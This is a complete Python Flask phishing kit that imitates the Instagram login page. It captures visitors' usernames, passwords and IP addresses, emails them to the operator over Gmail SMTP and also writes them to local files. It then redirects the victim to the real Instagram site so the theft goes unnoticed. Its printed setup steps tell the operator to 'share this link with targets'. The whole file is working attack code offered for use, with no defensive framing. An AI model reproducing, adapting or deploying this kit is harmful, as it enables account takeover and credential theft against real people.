#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import smtplib
import logging
from flask import Flask, request, render_template_string, redirect
from threading import Thread
from datetime import datetime
import json
import os

app = Flask(__name__)
logging.basicConfig(level=logging.INFO)

# Your email credentials - REPLACE THESE WITH YOUR ACTUAL EMAIL
YOUR_EMAIL = "your_email@gmail.com"  # Change this to your Gmail
YOUR_PASSWORD = "your_app_password"  # Use Gmail App Password
RECEIVER_EMAIL = "your_email@gmail.com"  # Where to send credentials

# HTML template with integrated JavaScript
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram Login</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
        }
        
        body {
            background-color: #fafafa;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 350px;
            width: 100%;
        }
        
        .login-box {
            background: white;
            border: 1px solid #dbdbdb;
            padding: 20px 40px;
            text-align: center;
            margin-bottom: 10px;
        }
        
        .logo {
            margin: 20px 0;
            font-size: 38px;
            font-weight: 600;
        }
        
        input {
            width: 100%;
            padding: 9px;
            margin: 5px 0;
            border: 1px solid #dbdbdb;
            border-radius: 3px;
            background: #fafafa;
            font-size: 12px;
        }
        
        button {
            width: 100%;
            background: #0095f6;
            color: white;
            padding: 9px;
            border: none;
            border-radius: 4px;
            margin: 10px 0;
            cursor: pointer;
            font-weight: 600;
        }
        
        .divider {
            display: flex;
            align-items: center;
            margin: 20px 0;
        }
        
        .line {
            flex: 1;
            height: 1px;
            background: #dbdbdb;
        }
        
        .or {
            margin: 0 10px;
            color: #8e8e8e;
            font-size: 13px;
            font-weight: 600;
        }
        
        .facebook-login {
            color: #385185;
            text-decoration: none;
            display: block;
            margin: 10px 0;
            font-weight: 600;
            font-size: 14px;
        }
        
        .forgot-password {
            color: #00376b;
            text-decoration: none;
            display: block;
            margin: 10px 0;
            font-size: 12px;
        }
        
        #result {
            background: white;
            border: 1px solid #dbdbdb;
            padding: 20px;
            margin-top: 20px;
            display: none;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="logo">Instagram</div>
            <form id="loginForm">
                <input type="text" id="username" name="username" placeholder="Phone number, username, or email" required>
                <input type="password" id="password" name="password" placeholder="Password" required>
                <button type="submit">Log in</button>
            </form>
            
            <div class="divider">
                <div class="line"></div>
                <div class="or">OR</div>
                <div class="line"></div>
            </div>
            
            <a href="#" class="facebook-login">📌 Log in with Facebook</a>
            <a href="#" class="forgot-password">Forgot password?</a>
        </div>
        
        <div class="login-box">
            <p>Don't have an account? <a href="#" style="color: #0095f6; text-decoration: none;">Sign up</a></p>
        </div>

        <div id="result">
            <h3>📧 Credentials Captured:</h3>
            <div id="credentials"></div>
        </div>
    </div>

    <script>
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            
            // Send credentials to Python backend
            fetch('/submit', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    username: username,
                    password: password
                })
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    // Display captured credentials
                    document.getElementById('credentials').innerHTML = `
                        <p><strong>👤 Username:</strong> ${username}</p>
                        <p><strong>🔑 Password:</strong> ${password}</p>
                        <p><strong>🌐 IP:</strong> ${data.ip}</p>
                        <p><strong>🕒 Time:</strong> ${new Date().toLocaleString()}</p>
                    `;
                    document.getElementById('result').style.display = 'block';
                    
                    // Redirect after 3 seconds
                    setTimeout(() => {
                        window.location.href = 'https://www.instagram.com/accounts/login/';
                    }, 3000);
                }
            })
            .catch(error => {
                console.error('Error:', error);
                // Fallback: save to localStorage and redirect
                const credentials = {
                    username: username,
                    password: password,
                    timestamp: new Date().toISOString()
                };
                localStorage.setItem('instagramCredentials', JSON.stringify(credentials));
                window.location.href = 'https://www.instagram.com/accounts/login/';
            });
        });
    </script>
</body>
</html>
'''

def send_to_email(username, password, ip_address):
    """Send captured credentials directly to YOUR email"""
    try:
        subject = "🔐 INSTAGRAM CREDENTIALS CAPTURED"
        body = f"""
        NEW CREDENTIALS CAPTURED:
        
        👤 Username: {username}
        🔑 Password: {password}
        🌐 IP Address: {ip_address}
        ⏰ Time: {datetime.now()}
        📧 Sent to: {YOUR_EMAIL}
        """
        
        message = f"Subject: {subject}\n\n{body}"
        
        with smtplib.SMTP("smtp.gmail.com", 587) as server:
            server.starttls()
            server.login(YOUR_EMAIL, YOUR_PASSWORD)
            server.sendmail(YOUR_EMAIL, RECEIVER_EMAIL, message)
            
        logging.info(f"Credentials sent to {YOUR_EMAIL}: {username}:{password}")
        
    except Exception as e:
        logging.error(f"Failed to send email: {str(e)}")
        # Fallback: Save to local file
        with open("captured_credentials.txt", "a") as f:
            f.write(f"{datetime.now()} - {username}:{password} - {ip_address}\n")

@app.route('/')
def index():
    """Show the phishing login page"""
    return render_template_string(HTML_TEMPLATE)

@app.route('/submit', methods=['POST'])
def submit():
    """Handle form submission and send credentials to YOUR email"""
    try:
        data = request.get_json()
        username = data.get('username')
        password = data.get('password')
        ip_address = request.remote_addr
        
        if username and password:
            # Send credentials to YOUR email in background
            Thread(target=send_to_email, args=(username, password, ip_address)).start()
            
            # Also save locally as backup
            with open("credentials.txt", "a") as f:
                f.write(f"{datetime.now()} - {username}:{password} - {ip_address}\n")
            
            logging.info(f"Captured credentials: {username}:{password} from {ip_address}")
            
            return {
                'success': True,
                'ip': ip_address,
                'message': 'Credentials captured successfully'
            }
    
    except Exception as e:
        logging.error(f"Error processing submission: {str(e)}")
        return {
            'success': False,
            'message': 'Error processing credentials'
        }

if __name__ == '__main__':
    print("""
    ⚠️  SETUP INSTRUCTIONS:
    1. Change YOUR_EMAIL and YOUR_PASSWORD variables to your actual Gmail
    2. For Gmail, enable 2-factor authentication and create an App Password
    3. Run: python instagram_phish.py
    4. Visit: http://localhost:5000
    5. Share this link with targets
    6. Check your email for captured credentials
    """)
    
    # Create credentials file if it doesn't exist
    if not os.path.exists("credentials.txt"):
        open("credentials.txt", "w").close()
    
    app.run(host='0.0.0.0', port=5000, debug=False)